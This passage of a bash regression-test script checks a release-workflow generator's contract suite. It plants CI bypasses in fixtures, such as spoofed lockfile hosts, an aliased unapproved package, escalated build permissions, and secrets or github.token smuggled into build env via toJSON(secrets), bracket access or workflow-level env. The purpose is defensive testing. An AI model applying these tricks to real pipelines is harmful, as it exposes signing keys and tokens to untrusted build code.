schedule_adopter_script "$private_acquisition_lock_root_resolved_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "emitted suite accepted a resolved root lock entry"
else
  grep -qF 'repository lock differs from the generated private package authorization' "$ADOPTER_LOG" \
    && pass "emitted suite rejects a resolved root lock entry" \
    || fail "emitted suite rejected a resolved root lock entry for the wrong reason: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"

private_acquisition_lock_full_width_host_adopter="$tmproot/adopter-artifact-private-lock-full-width-host"
if caller_case_prepare "$(basename "$private_acquisition_lock_full_width_host_adopter")" owner_90; then
  ensure_private_artifact_adopter
  cp -a "$private_artifact_adopter" "$private_acquisition_lock_full_width_host_adopter"
  python3 - "$private_acquisition_lock_full_width_host_adopter/package-lock.json" <<'PY'
import json
import sys

path = sys.argv[1]
lock = json.load(open(path, encoding="utf-8"))
lock["packages"]["node_modules/innocent"] = {
    "version": "1.0.0",
    "resolved": "https://npm\uff0epkg.github.com/download/@verjson/secret/1.0.0/hash",
    "integrity": "sha512-" + "A" * 86 + "==",
}
json.dump(lock, open(path, "w", encoding="utf-8"))
PY
  git -C "$private_acquisition_lock_full_width_host_adopter" add -A
  git -C "$private_acquisition_lock_full_width_host_adopter" commit -qm 'lock a full-width-dot GitHub Packages host'
fi
schedule_adopter_script "$private_acquisition_lock_full_width_host_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "emitted suite accepted a full-width-dot GitHub Packages host"
else
  grep -qF 'repository lock differs from the generated private package authorization' "$ADOPTER_LOG" \
    && pass "emitted suite rejects a full-width-dot GitHub Packages host" \
    || fail "emitted suite rejected a full-width-dot GitHub Packages host for the wrong reason: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"

private_acquisition_comment_private_adopter="$tmproot/adopter-artifact-private-comment-private"
if caller_case_prepare "$(basename "$private_acquisition_comment_private_adopter")" owner_91; then
  ensure_private_artifact_adopter
  cp -a "$private_artifact_adopter" "$private_acquisition_comment_private_adopter"
  mutate_private_acquisition "$private_acquisition_comment_private_adopter/.github/workflows/release.yml" comment-private \
    || fail "the comment-private private acquisition fixture no longer matches generated output"
  git -C "$private_acquisition_comment_private_adopter" commit -aqm 'a widened script allowlist hidden behind a comment'
fi
schedule_adopter_script "$private_acquisition_comment_private_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "emitted suite accepted a widened script allowlist hidden behind a comment"
else
  grep -qF 'private package allowlist differs from the generated contract' "$ADOPTER_LOG" \
    && pass "emitted suite rejects a widened script allowlist hidden behind a comment" \
    || fail "emitted suite rejected a widened script allowlist hidden behind a comment for the wrong reason: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"

private_acquisition_comment_internal_adopter="$tmproot/adopter-artifact-private-comment-internal"
if caller_case_prepare "$(basename "$private_acquisition_comment_internal_adopter")" owner_92; then
  ensure_private_artifact_adopter
  cp -a "$private_artifact_adopter" "$private_acquisition_comment_internal_adopter"
  mutate_private_acquisition "$private_acquisition_comment_internal_adopter/.github/workflows/release.yml" comment-internal \
    || fail "the comment-internal private acquisition fixture no longer matches generated output"
  git -C "$private_acquisition_comment_internal_adopter" commit -aqm 'a widened lock allowlist hidden behind a comment'
fi
schedule_adopter_script "$private_acquisition_comment_internal_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "emitted suite accepted a widened lock allowlist hidden behind a comment"
else
  grep -qF 'private package allowlist differs from the generated contract' "$ADOPTER_LOG" \
    && pass "emitted suite rejects a widened lock allowlist hidden behind a comment" \
    || fail "emitted suite rejected a widened lock allowlist hidden behind a comment for the wrong reason: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"

private_acquisition_comment_both_adopter="$tmproot/adopter-artifact-private-comment-both"
if caller_case_prepare "$(basename "$private_acquisition_comment_both_adopter")" owner_93; then
  ensure_private_artifact_adopter
  cp -a "$private_artifact_adopter" "$private_acquisition_comment_both_adopter"
  mutate_private_acquisition "$private_acquisition_comment_both_adopter/.github/workflows/release.yml" comment-both \
    || fail "the comment-both private acquisition fixture no longer matches generated output"
  git -C "$private_acquisition_comment_both_adopter" commit -aqm 'both allowlists widened behind comments'
fi
schedule_adopter_script "$private_acquisition_comment_both_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "emitted suite accepted both allowlists widened behind comments"
else
  grep -qF 'private package allowlist differs from the generated contract' "$ADOPTER_LOG" \
    && pass "emitted suite rejects both allowlists widened behind comments" \
    || fail "emitted suite rejected both allowlists widened behind comments for the wrong reason: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"

private_acquisition_lock_trailing_dot_host_adopter="$tmproot/adopter-artifact-private-lock-trailing-dot-host"
if caller_case_prepare "$(basename "$private_acquisition_lock_trailing_dot_host_adopter")" owner_94; then
  ensure_private_artifact_adopter
  cp -a "$private_artifact_adopter" "$private_acquisition_lock_trailing_dot_host_adopter"
  python3 - "$private_acquisition_lock_trailing_dot_host_adopter/package-lock.json" <<'PY'
import json
import sys

path = sys.argv[1]
lock = json.load(open(path, encoding="utf-8"))
lock["packages"]["node_modules/innocent"] = {
    "version": "1.0.0",
    "resolved": "https://npm.pkg.github.com./download/@verjson/secret/1.0.0/hash",
    "integrity": "sha512-" + "A" * 86 + "==",
}
json.dump(lock, open(path, "w", encoding="utf-8"))
PY
  git -C "$private_acquisition_lock_trailing_dot_host_adopter" add -A
  git -C "$private_acquisition_lock_trailing_dot_host_adopter" commit -qm 'lock a trailing-dot GitHub Packages host'
fi
schedule_adopter_script "$private_acquisition_lock_trailing_dot_host_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "emitted suite accepted a trailing-dot GitHub Packages host"
else
  grep -qF 'repository lock differs from the generated private package authorization' "$ADOPTER_LOG" \
    && pass "emitted suite rejects a trailing-dot GitHub Packages host" \
    || fail "emitted suite rejected a trailing-dot GitHub Packages host for the wrong reason: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"

private_acquisition_lock_tab_in_path_adopter="$tmproot/adopter-artifact-private-lock-tab-in-path"
if caller_case_prepare "$(basename "$private_acquisition_lock_tab_in_path_adopter")" owner_95; then
  ensure_private_artifact_adopter
  cp -a "$private_artifact_adopter" "$private_acquisition_lock_tab_in_path_adopter"
  python3 - "$private_acquisition_lock_tab_in_path_adopter/package-lock.json" <<'PY'
import json
import sys

path = sys.argv[1]
lock = json.load(open(path, encoding="utf-8"))
entry = lock["packages"]["node_modules/@verjson/ai"]
entry["resolved"] = entry["resolved"].replace("/hash", "/ha\tsh")
json.dump(lock, open(path, "w", encoding="utf-8"))
PY
  git -C "$private_acquisition_lock_tab_in_path_adopter" add -A
  git -C "$private_acquisition_lock_tab_in_path_adopter" commit -qm 'lock a tab in an approved GitHub Packages download path'
fi
schedule_adopter_script "$private_acquisition_lock_tab_in_path_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "emitted suite accepted a tab in an approved GitHub Packages download path"
else
  grep -qF 'repository lock differs from the generated private package authorization' "$ADOPTER_LOG" \
    && pass "emitted suite rejects a tab in an approved GitHub Packages download path" \
    || fail "emitted suite rejected a tab in an approved GitHub Packages download path for the wrong reason: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"

private_acquisition_alias_adopter="$tmproot/adopter-artifact-private-alias"
if caller_case_prepare "$(basename "$private_acquisition_alias_adopter")" owner_96; then
  ensure_private_artifact_adopter
  cp -a "$private_artifact_adopter" "$private_acquisition_alias_adopter"
  python3 - "$private_acquisition_alias_adopter/package-lock.json" <<'PY'
import json
import sys

path = sys.argv[1]
lock = json.load(open(path, encoding="utf-8"))
# An npm alias installs an unapproved GitHub Packages package under a
# name outside the @verjson scope, so path-keyed allowlists never see it.
lock["packages"]["node_modules/innocent"] = {
    "name": "@verjson/unapproved",
    "version": "1.0.0",
    "resolved": "https://npm.pkg.github.com/download/@verjson/unapproved/1.0.0/hash",
    "integrity": "sha512-" + "A" * 86 + "==",
}
json.dump(lock, open(path, "w", encoding="utf-8"))
PY
  git -C "$private_acquisition_alias_adopter" commit -aqm 'alias an unapproved private package'
fi
schedule_adopter_script "$private_acquisition_alias_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "emitted suite accepted an aliased unapproved private package"
else
  grep -qF 'repository lock differs from the generated private package authorization' "$ADOPTER_LOG" \
    && pass "emitted suite rejects an aliased unapproved private package" \
    || fail "emitted suite rejected the aliased private package for the wrong reason: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"

acquisition_github_token_adopter="$tmproot/adopter-artifact-acquisition-github-token"
if caller_case_prepare "$(basename "$acquisition_github_token_adopter")" owner_97; then
  ensure_private_artifact_adopter
  cp -a "$private_artifact_adopter" "$acquisition_github_token_adopter"
  python3 - "$acquisition_github_token_adopter/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
text = open(path, encoding="utf-8").read()
start = text.index("  acquire-private-dependencies:\n")
end = text.index("\n  build:", start)
needle = "          NODE_AUTH_TOKEN: ${{ secrets.NODE_AUTH_TOKEN }}\n"
token_index = text.find(needle, start, end)
if token_index < 0:
    raise SystemExit("private acquisition token fixture no longer matches generated output")
replacement = needle + "          PRIVATE_GITHUB_TOKEN: ${{ format('{{{0}}}', github.token) }}\n"
text = text[:token_index] + replacement + text[token_index + len(needle):]
open(path, "w", encoding="utf-8").write(text)
PY
  git -C "$acquisition_github_token_adopter" commit -aqm 'leak github.token into private acquisition'
fi
schedule_adopter_script "$acquisition_github_token_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "emitted suite accepted a release-artifact acquisition step receiving github.token"
else
  grep -qF 'private acquisition exposes credentials or another secret context' "$ADOPTER_LOG" \
    && pass "emitted suite rejects GitHub token access during private acquisition" \
    || fail "emitted suite rejected the acquisition token leak for the wrong reason: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"

private_selector_adopter="$tmproot/adopter-artifact-private-selector"
if caller_case_prepare "$(basename "$private_selector_adopter")" owner_98; then
  ensure_private_artifact_adopter
  cp -a "$private_artifact_adopter" "$private_selector_adopter"
  sed -i "s/- os: \${{ fromJSON(vars.CI_LANE_TRUSTED_WINDOWS) }}/- os: 'vars.CI_LANE_TRUSTED_WINDOWS'/g" \
    "$private_selector_adopter/.github/workflows/release.yml"
  git -C "$private_selector_adopter" commit -aqm 'replace runner expression with silent literal typo'
fi
schedule_adopter_script "$private_selector_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "emitted suite accepted a silent variable-name runner literal"
else
  grep -qF 'unreviewed runner selector' "$ADOPTER_LOG" \
    && pass "emitted suite rejects silent variable-name runner literals" \
    || fail "emitted suite rejected runner typo for the wrong reason: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"

broken_artifact_adopter="$tmproot/adopter-artifact-broken-build-gate"
if caller_case_prepare "$(basename "$broken_artifact_adopter")" owner_99; then
  ensure_artifact_adopter
  cp -a "$artifact_adopter" "$broken_artifact_adopter"
  sed -i 's/needs: \[verify, snapshot\]$/needs: verify/' \
    "$broken_artifact_adopter/.github/workflows/release.yml"
  git -C "$broken_artifact_adopter" commit -aqm 'drop the build job ordering gate'
fi
schedule_adopter_script "$broken_artifact_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "emitted suite accepted a release-artifact caller whose build job dropped needs: [verify, snapshot]"
else
  grep -qF 'does not gate the build matrix on both verification and snapshot state' "$ADOPTER_LOG" \
    && pass "emitted suite rejects a release-artifact caller with a broken build-job gate" \
    || fail "emitted suite rejected the broken build job, but for the wrong reason: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"

# Reproduces a real, empirically-verified exploit: the generated contract-test
# must reject a build job hand-edited to escalate permissions or to smuggle in
# the release App private key — the credential that mints main-protection-bypass
# tokens — since scripts/release-build.sh runs adopter-owned (potentially
# third-party) build tooling on caller-chosen runners (#975 review finding).
escalated_permissions_adopter="$tmproot/adopter-artifact-escalated-permissions"
if caller_case_prepare "$(basename "$escalated_permissions_adopter")" owner_100; then
  ensure_artifact_adopter
  cp -a "$artifact_adopter" "$escalated_permissions_adopter"
  awk '
    /^  build:[[:space:]]*$/ { in_build = 1 }
    in_build && /^  [A-Za-z0-9_.-]+:[[:space:]]*$/ && $0 !~ /^  build:/ { in_build = 0 }
    in_build && /^    permissions:[[:space:]]*$/ { print; getline; sub(/contents: read/, "contents: write"); print; next }
    { print }
  ' "$escalated_permissions_adopter/.github/workflows/release.yml" \
    >"$escalated_permissions_adopter/.github/workflows/release.yml.new"
  mv "$escalated_permissions_adopter/.github/workflows/release.yml.new" \
    "$escalated_permissions_adopter/.github/workflows/release.yml"
  awk '
    /^  build:[[:space:]]*$/ { in_build = 1 }
    in_build && /^  [A-Za-z0-9_.-]+:[[:space:]]*$/ && $0 !~ /^  build:/ { in_build = 0 }
    in_build { print }
  ' "$escalated_permissions_adopter/.github/workflows/release.yml" \
    | grep -F 'contents: write' >/dev/null \
    || fail "test setup did not actually escalate the build job's permissions to contents: write"
  git -C "$escalated_permissions_adopter" commit -aqm 'escalate the build job to contents: write'
fi
schedule_adopter_script "$escalated_permissions_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "emitted suite accepted a release-artifact caller whose build job was escalated to contents: write"
else
  grep -qF 'build job grants more than contents-read' "$ADOPTER_LOG" \
    && pass "emitted suite rejects a release-artifact caller with an escalated build-job permission" \
    || fail "emitted suite rejected the escalated build job, but for the wrong reason: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"

leaked_secret_adopter="$tmproot/adopter-artifact-leaked-secret"
if caller_case_prepare "$(basename "$leaked_secret_adopter")" owner_101; then
  ensure_artifact_adopter
  cp -a "$artifact_adopter" "$leaked_secret_adopter"
  sed -i \
    's/RELEASE_VERSION: \${{ needs.verify.outputs.version }}/RELEASE_VERSION: ${{ needs.verify.outputs.version }}\n          RELEASE_APP_PRIVATE_KEY: ${{ secrets.RELEASE_APP_PRIVATE_KEY }}/' \
    "$leaked_secret_adopter/.github/workflows/release.yml"
  grep -qF 'RELEASE_APP_PRIVATE_KEY: ${{ secrets.RELEASE_APP_PRIVATE_KEY }}' \
    "$leaked_secret_adopter/.github/workflows/release.yml" \
    || fail "test setup did not actually inject RELEASE_APP_PRIVATE_KEY into the build step's env"
  git -C "$leaked_secret_adopter" commit -aqm 'leak the release App private key into the build step env'
fi
schedule_adopter_script "$leaked_secret_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "emitted suite accepted a release-artifact caller whose build step env leaked RELEASE_APP_PRIVATE_KEY"
else
  grep -qF 'build job references a secrets context' "$ADOPTER_LOG" \
    && pass "emitted suite rejects a release-artifact caller with a release-App secret leaked into the build job" \
    || fail "emitted suite rejected the leaked secret, but for the wrong reason: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"

# A second independent review found the dot-accessor-only pattern above
# (secrets\.) is itself bypassable three ways, all reproduced end-to-end
# against a real generated caller before this fix: bracket-index access,
# toJSON(secrets), and workflow-level env: indirection. Each must now be
# rejected too (#975 review finding, round 2).

bracket_secret_adopter="$tmproot/adopter-artifact-bracket-secret"
if caller_case_prepare "$(basename "$bracket_secret_adopter")" owner_102; then
  ensure_artifact_adopter
  cp -a "$artifact_adopter" "$bracket_secret_adopter"
  sed -i \
    "s/RELEASE_VERSION: \${{ needs.verify.outputs.version }}/RELEASE_VERSION: \${{ needs.verify.outputs.version }}\n          RELEASE_APP_PRIVATE_KEY: \${{ secrets['RELEASE_APP_PRIVATE_KEY'] }}/" \
    "$bracket_secret_adopter/.github/workflows/release.yml"
  grep -qF "RELEASE_APP_PRIVATE_KEY: \${{ secrets['RELEASE_APP_PRIVATE_KEY'] }}" \
    "$bracket_secret_adopter/.github/workflows/release.yml" \
    || fail "test setup did not actually inject a bracket-syntax secrets[...] reference into the build step's env"
  git -C "$bracket_secret_adopter" commit -aqm 'leak the release App private key via secrets[...] bracket syntax'
fi
schedule_adopter_script "$bracket_secret_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "emitted suite accepted a release-artifact caller whose build step env leaked a secret via bracket syntax (secrets['NAME'])"
else
  grep -qF 'build job references a secrets context' "$ADOPTER_LOG" \
    && pass "emitted suite rejects a release-artifact caller leaking a secret via bracket syntax" \
    || fail "emitted suite rejected the bracket-syntax leak, but for the wrong reason: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"

tojson_secret_adopter="$tmproot/adopter-artifact-tojson-secret"
if caller_case_prepare "$(basename "$tojson_secret_adopter")" owner_103; then
  ensure_artifact_adopter
  cp -a "$artifact_adopter" "$tojson_secret_adopter"
  sed -i \
    's/RELEASE_VERSION: \${{ needs.verify.outputs.version }}/RELEASE_VERSION: ${{ needs.verify.outputs.version }}\n          ALL_SECRETS: ${{ toJSON(secrets) }}/' \
    "$tojson_secret_adopter/.github/workflows/release.yml"
  grep -qF 'ALL_SECRETS: ${{ toJSON(secrets) }}' \
    "$tojson_secret_adopter/.github/workflows/release.yml" \
    || fail "test setup did not actually inject a toJSON(secrets) dump into the build step's env"
  git -C "$tojson_secret_adopter" commit -aqm 'dump every secret into the build step env via toJSON(secrets)'
fi
schedule_adopter_script "$tojson_secret_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "emitted suite accepted a release-artifact caller whose build step env dumped the entire secrets context via toJSON(secrets)"
else
  grep -qF 'build job references a secrets context' "$ADOPTER_LOG" \
    && pass "emitted suite rejects a release-artifact caller dumping secrets via toJSON(secrets)" \
    || fail "emitted suite rejected the toJSON(secrets) leak, but for the wrong reason: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"

github_token_build_adopter="$tmproot/adopter-artifact-github-token-build"
if caller_case_prepare "$(basename "$github_token_build_adopter")" owner_104; then
  ensure_artifact_adopter
  cp -a "$artifact_adopter" "$github_token_build_adopter"
  python3 - "$github_token_build_adopter/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
text = open(path, encoding="utf-8").read()
start = text.index("  build:\n")
end = text.index("\n  publish:", start)
needle = "          RELEASE_VERSION: ${{ needs.verify.outputs.version }}\n"
token_index = text.find(needle, start, end)
if token_index < 0:
    raise SystemExit("build GitHub token fixture no longer matches generated output")
replacement = needle + "          PRIVATE_GITHUB_TOKEN: ${{ format('{{{0}}}', github.token) }}\n"
text = text[:token_index] + replacement + text[token_index + len(needle):]
open(path, "w", encoding="utf-8").write(text)
PY
  grep -qF "PRIVATE_GITHUB_TOKEN: \${{ format('{{{0}}}', github.token) }}" \
    "$github_token_build_adopter/.github/workflows/release.yml" \
    || fail "test setup did not inject a wrapped github.token into the release-artifact build job"
  git -C "$github_token_build_adopter" commit -aqm 'leak wrapped github.token into build environment'
fi
schedule_adopter_script "$github_token_build_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "emitted suite accepted a release-artifact caller exposing github.token to its build job"
else
  grep -qF 'build job references a secrets context' "$ADOPTER_LOG" \
    && pass "emitted suite rejects a release-artifact build job receiving github.token" \
    || fail "emitted suite rejected the build token leak, but for the wrong reason: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"

github_context_build_adopter="$tmproot/adopter-artifact-github-context-build"
if caller_case_prepare "$(basename "$github_context_build_adopter")" owner_105; then
  ensure_artifact_adopter
  cp -a "$artifact_adopter" "$github_context_build_adopter"
  python3 - "$github_context_build_adopter/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
text = open(path, encoding="utf-8").read()
start = text.index("  build:\n")
end = text.index("\n  publish:", start)
needle = "          RELEASE_VERSION: ${{ needs.verify.outputs.version }}\n"
token_index = text.find(needle, start, end)
if token_index < 0:
    raise SystemExit("build GitHub context fixture no longer matches generated output")
replacement = needle + "          PRIVATE_GITHUB_CONTEXT: ${{ toJSON(github) }}\n"
text = text[:token_index] + replacement + text[token_index + len(needle):]
open(path, "w", encoding="utf-8").write(text)
PY
  grep -qF 'PRIVATE_GITHUB_CONTEXT: ${{ toJSON(github) }}' \
    "$github_context_build_adopter/.github/workflows/release.yml" \
    || fail "test setup did not inject a serialized github context into the release-artifact build job"
  git -C "$github_context_build_adopter" commit -aqm 'leak github context into build environment'
fi
schedule_adopter_script "$github_context_build_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "emitted suite accepted a release-artifact caller serializing the github context in its build job"
else
  grep -qF 'build job references a secrets context' "$ADOPTER_LOG" \
    && pass "emitted suite rejects a release-artifact build job serializing github context" \
    || fail "emitted suite rejected the serialized GitHub context, but for the wrong reason: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"

toplevel_env_secret_adopter="$tmproot/adopter-artifact-toplevel-env-secret"
ensure_artifact_adopter
cp -a "$artifact_adopter" "$toplevel_env_secret_adopter"
awk '
  /^jobs:[[:space:]]*$/ && !done {
    print "env:"
    print "  RELEASE_APP_PRIVATE_KEY: ${{ secrets.RELEASE_APP_PRIVATE_KEY }}"
    print ""
    done = 1
  }
  { print }
' "$toplevel_env_secret_adopter/.github/workflows/release.yml" \
  >"$toplevel_env_secret_adopter/.github/workflows/release.yml.new"
mv "$toplevel_env_secret_adopter/.github/workflows/release.yml.new" \
  "$toplevel_env_secret_adopter/.github/workflows/release.yml"
sed -i \
  's/RELEASE_VERSION: \${{ needs.verify.outputs.version }}/RELEASE_VERSION: ${{ needs.verify.outputs.version }}\n          RELEASE_APP_PRIVATE_KEY: ${{ env.RELEASE_APP_PRIVATE_KEY }}/' \
  "$toplevel_env_secret_adopter/.github/workflows/release.yml"
grep -qE '^env:[[:space:]]*$' "$toplevel_env_secret_adopter/.github/workflows/release.yml" \
  || fail "test setup did not actually add a workflow-level env: block"
grep -qF 'RELEASE_APP_PRIVATE_KEY: ${{ env.RELEASE_APP_PRIVATE_KEY }}' \
  "$toplevel_env_secret_adopter/.github/workflows/release.yml" \
  || fail "test setup did not actually make the build step consume the workflow-level env indirection"
# The literal word "secrets" never appears inside the build: job block itself
# in this bypass — it only appears in the workflow-level env: block the build
# job indirectly reads via ${{ env.RELEASE_APP_PRIVATE_KEY }} — so this proves
# the per-job secrets scan alone cannot catch it; only the workflow-level env:
# block rejection can.
build_job_slice="$(awk '
  /^  build:[[:space:]]*$/ { in_job = 1 }
  in_job && /^  [A-Za-z0-9_.-]+:[[:space:]]*$/ && $0 !~ /^  build:/ { exit }
  in_job { print }
' "$toplevel_env_secret_adopter/.github/workflows/release.yml")"
! grep -q 'secrets' <<<"$build_job_slice" \
  || fail "test setup leaked the literal word secrets into the build job block, which would make this test pass for the wrong reason"
if caller_case_prepare "$(basename "$toplevel_env_secret_adopter")" owner_106; then
  git -C "$toplevel_env_secret_adopter" commit -aqm 'leak the release App private key via a workflow-level env: indirection'
fi
schedule_adopter_script "$toplevel_env_secret_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "emitted suite accepted a release-artifact caller smuggling a secret through a workflow-level env: block"
else
  grep -qF 'declares a workflow-level env: block' "$ADOPTER_LOG" \
    && pass "emitted suite rejects a release-artifact caller smuggling a secret through a workflow-level env: block" \
    || fail "emitted suite rejected the workflow-level env indirection, but for the wrong reason: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"

# --------------------------------------------------------------------------
# release-snapshot (#1206): a snapshot-only release caller for adopters that
# publish nothing from the release workflow — concretely, a repository whose
# container images are published by a separate, independently triggered
# workflow, but which still cuts versioned releases and therefore accumulates
# NEXT/ fragments that must be consumed into CHANGELOG/<version>.md. Before this
# mode, "no release caller at all" was their only option, which left NEXT/
# permanently unconsumed.
# --------------------------------------------------------------------------

read_generated_fixture snapshot_release release-snapshot "$sha"
release_auth_environment_note='# The step clears shell startup, loader, and Git settings that could alter this lookup.'
release_auth_isolation_note='# Run Git with env -i and send its auth header over stdin; do not export it.'
grep -qF -- "$release_auth_environment_note" <<<"$release_node_workflow" \
  && grep -qF -- "$release_auth_isolation_note" <<<"$release_node_workflow" \
  && pass "release-node documents its isolated release-state Git environment (#1715)" \
  || fail "release-node omits the release-state environment explanation (#1715)"
grep -qF -- "$release_auth_environment_note" <<<"$artifact_release" \
  && grep -qF -- "$release_auth_isolation_note" <<<"$artifact_release" \
  && pass "release-artifact documents its isolated release-state Git environment (#1715)" \
  || fail "release-artifact omits the release-state environment explanation (#1715)"
grep -qF -- "$release_auth_environment_note" <<<"$snapshot_release" \
  && grep -qF -- "$release_auth_isolation_note" <<<"$snapshot_release" \
  && pass "release-snapshot documents its isolated release-state Git environment (#1715)" \
  || fail "release-snapshot omits the release-state environment explanation (#1715)"
grep -qE '^  verify:$' <<<"$snapshot_release" \
  && grep -qE '^  snapshot:$' <<<"$snapshot_release" \
  && grep -qE '^  publish:$' <<<"$snapshot_release" \
  && ! grep -qE '^  build:$' <<<"$snapshot_release" \
  && ! grep -q 'uses:.*node-release\.yml' <<<"$snapshot_release" \
  && pass "release-snapshot emits verify/snapshot/publish with no build or publication stage" \
  || fail "release-snapshot did not emit the snapshot-only release shape"

# #1616: the publish job runs in its own job context, so it cannot read
# `steps.release-version` — that step ID exists only inside the `verify` job.
# Regression: publish's tag/note verification step once read the version from
# `steps.release-version.outputs.version` (always empty there), so the exact-tag
# check failed on every release.
# A snapshot-only adopter need not be a Node project (#1206): its package steps
# are guarded on package.json and a repository without one must verify through
# its own scripts/release-verify.sh rather than falling back to npm test. That
# hook may itself run on Node, which package metadata cannot announce, so the
# configured Node runtime is installed whether or not package.json exists (#1906).
snapshot_verify_job="$(awk '/^  verify:[[:space:]]*$/{seen=1} /^  snapshot:[[:space:]]*$/{seen=0} seen' <<<"$snapshot_release")"
snapshot_setup_node_condition="$(awk '
  /^      - uses: actions\/setup-node@/ { found = 1; next }
  found && /^      - / { exit }
  found && /^        if: / { sub(/^        if: /, ""); print; exit }
' <<<"$snapshot_verify_job")"
[ "$snapshot_setup_node_condition" = "steps.release-version.outputs.selected == 'true'" ] \
  && pass "release-snapshot installs the configured Node runtime whether or not package.json exists (#1906)" \
  || fail "release-snapshot gates setup-node on something other than the selected release, so a package-less Node-based verify hook runs without its configured Node: ${snapshot_setup_node_condition:-<no condition>}"
[ "$(grep -cF "&& hashFiles('package.json') != ''" <<<"$snapshot_verify_job")" -eq 6 ] \
  && grep -qF 'elif [ ! -f package.json ]; then' <<<"$snapshot_verify_job" \
  && grep -qF 'No package.json and no executable scripts/release-verify.sh' <<<"$snapshot_verify_job" \
  && pass "release-snapshot guards dependency acquisition and installation, lifecycle execution, and version stamping on package.json and fails closed without a verify hook (#1206)" \
  || fail "release-snapshot still assumes a Node project: a non-npm adopter would fail at npm ci or verify nothing"
snapshot_publish_job="$(awk '/^  publish:[[:space:]]*$/{seen=1} seen' <<<"$snapshot_release")"
grep -qF 'VERSION: ${{ needs.verify.outputs.version }}' <<<"$snapshot_publish_job" \
  && ! grep -qF 'steps.release-version' <<<"$snapshot_publish_job" \
  && pass "release-snapshot publish job resolves VERSION from needs.verify, not the unreachable verify-job step" \
  || fail "release-snapshot publish job references steps.release-version, which does not exist outside the verify job (#1616)"

build_snapshot_adopter() {
  # An adopter that consumes NEXT/ but publishes nothing from the release
  # workflow: no package, no GitHub Release assets, no release-build.sh hook.
  local dir="$1"
  mkdir -p "$dir/NEXT" "$dir/scripts" "$dir/.github/workflows"
  write_generated_fixture "$dir/.github/CODEOWNERS" codeowners "$sha"
  write_generated_fixture "$dir/scripts/render-next.sh" renderer "$sha"
  write_generated_fixture "$dir/.github/workflows/changelog.yml" workflow "$sha"
  write_generated_fixture "$dir/.github/workflows/changelog-contract.yml" pr-gate "$sha"
  cp "$emitted" "$dir/scripts/changelog-contract.test.sh"
  chmod +x "$dir/scripts/render-next.sh" "$dir/scripts/changelog-contract.test.sh"
  write_generated_fixture "$dir/.github/workflows/release.yml" release-snapshot "$sha"
  cat >"$dir/NEXT/2026-09-01-issue-1206-first.md" <<'FRAGMENT'
---
date: 2026-09-01
issue: 1206
title: 'fix(caller): first snapshot-only entry'
---

Body.
FRAGMENT
  git -C "$dir" init -q
  git -C "$dir" config user.name Test
  git -C "$dir" config user.email test@example.com
  git -C "$dir" add -A
  git -C "$dir" commit -qm initial
}

snapshot_adopter="$tmproot/adopter-snapshot"
build_snapshot_adopter "$snapshot_adopter"
schedule_adopter_script "$snapshot_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  pass "emitted suite accepts a generated release-snapshot caller"
else
  fail "emitted suite rejects a generated release-snapshot caller: $(grep -m 1 '^FAIL' "$ADOPTER_LOG" || tail -2 "$ADOPTER_LOG")"
fi
# The check runs only inside the emitted suite's release-shape check; the
# release-snapshot rejection cases below exercise its refusals, and this shows
# it runs, and accepts, a discovered generated release caller (#1906).
if grep -qF "gives a package-less verification hook the configured Node $package_less_node_version (#1906)" "$ADOPTER_LOG"; then
  pass "emitted suite runs the package-less Node verification check on the release caller"
else
  fail "emitted suite never ran the package-less Node verification check on the release caller (#1906)"
fi
SCHED_SCRIPT
)"
held_snapshot="$tmproot/adopter-snapshot-held"
cp -a "$snapshot_adopter" "$held_snapshot"
